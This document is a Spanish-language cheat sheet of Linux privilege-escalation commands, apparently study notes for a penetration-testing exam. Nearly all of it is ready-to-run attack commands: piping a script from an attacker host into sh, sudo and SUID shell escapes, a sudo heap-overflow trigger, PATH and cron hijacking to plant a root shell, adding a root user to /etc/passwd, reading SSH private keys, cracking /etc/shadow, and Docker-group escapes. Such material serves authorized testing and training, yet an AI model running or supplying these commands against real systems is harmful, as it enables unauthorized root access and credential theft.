# Comandos — Escalada de privilegios en Linux

> Orden recomendado: `sudo -l` → SUID/capabilities → cron → servicios internos → ficheros escribibles → kernel. Consulta **GTFOBins** para cada binario: <https://gtfobins.github.io>

## Enumeración automática

```bash
# Sube linpeas y ejecútalo
curl http://$LHOST/linpeas.sh | sh            # o wget y ./linpeas.sh
./linpeas.sh -a | tee loot/linpeas.txt
# Alternativas
./lse.sh -l1 ; ./pspy64                        # pspy: ver procesos/cron en vivo
```
Entiende el hallazgo antes de explotarlo (en el examen tienes que explicarlo en el informe).

## Enumeración manual rápida

```bash
id; sudo -l
uname -a; cat /etc/os-release
cat /etc/passwd; ls -la /home/*
find / -perm -4000 -type f 2>/dev/null         # SUID
getcap -r / 2>/dev/null                         # capabilities
cat /etc/crontab; ls -la /etc/cron.*            # cron
ss -tlnp                                         # servicios en localhost
ps aux --forest
find / -writable -type f 2>/dev/null | grep -v '/proc'
cat ~/.bash_history; env
```

---

## 1) sudo -l

```bash
sudo -l
# Si puedes ejecutar un binario como root → GTFOBins
sudo /usr/bin/find . -exec /bin/sh \; -quit
sudo /usr/bin/vim -c ':!/bin/sh'
sudo env /bin/sh
# sudo con LD_PRELOAD / LD_LIBRARY_PATH permitido (env_keep)
# CVE sudo (Baron Samedit): sudo < 1.9.5p2
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
```

## 2) SUID / SGID

```bash
find / -perm -4000 -type f 2>/dev/null
# Binario SUID conocido → GTFOBins (ejemplos)
# nmap (interactivo), find, cp, bash, less, vim, base64, tar, env, python, perl
./bash -p
# Binario SUID que llama a otro sin ruta absoluta → PATH hijacking
export PATH=/tmp:$PATH; echo '/bin/bash -p' > /tmp/<binario>; chmod +x /tmp/<binario>
```

## 3) Capabilities

```bash
getcap -r / 2>/dev/null
# cap_setuid en python/perl → root
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

## 4) Cron jobs

```bash
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.*
# ./pspy64 para ver tareas que no aparecen en crontab
# Script de cron escribible o con wildcard → inyecta tu comando
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> <script_cron>
# Wildcard injection (tar): crea ficheros --checkpoint, etc.
```

## 5) Servicios internos / port-forward

```bash
ss -tlnp                 # algo escuchando solo en 127.0.0.1
# reenvía a tu Kali para atacarlo (ver 06-Pivoting)
ssh -L 8000:127.0.0.1:<puerto> <user>@$IP
```

## 6) Ficheros sensibles / credenciales

```bash
grep -riE 'password|passwd|pass=|secret|api' /var/www 2>/dev/null
cat /home/*/.ssh/id_rsa 2>/dev/null
find / -name "*.bak" -o -name "*.old" 2>/dev/null
# /etc/passwd escribible → añade usuario root
openssl passwd -1 -salt x pass123
echo 'hacker:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd; su hacker
# /etc/shadow legible → john
unshadow passwd shadow > un.txt; john --wordlist=rockyou.txt un.txt
```

## 7) Kernel exploits (último recurso)

```bash
uname -a
searchsploit linux kernel <version>
# DirtyPipe (5.8–5.16.11), DirtyCow (<4.8.3), PwnKit/pkexec (polkit), etc.
# Compila en una máquina igual; lee el exploit; úsalo solo si lo demás falla (pueden tumbar la máquina)
```

## 8) Otros vectores frecuentes

```bash
# Docker group
id | grep docker && docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# LXD group
# NFS no_root_squash (desde tu Kali, montado): compila SUID como root y ejecútalo en la víctima
# Python library hijacking (script root importa módulo escribible)
```

> Si consigues root → captura `proof.txt` con `cat` **y** `ip a` en pantalla ([capturas](../Informe/Capturas-obligatorias.md)).
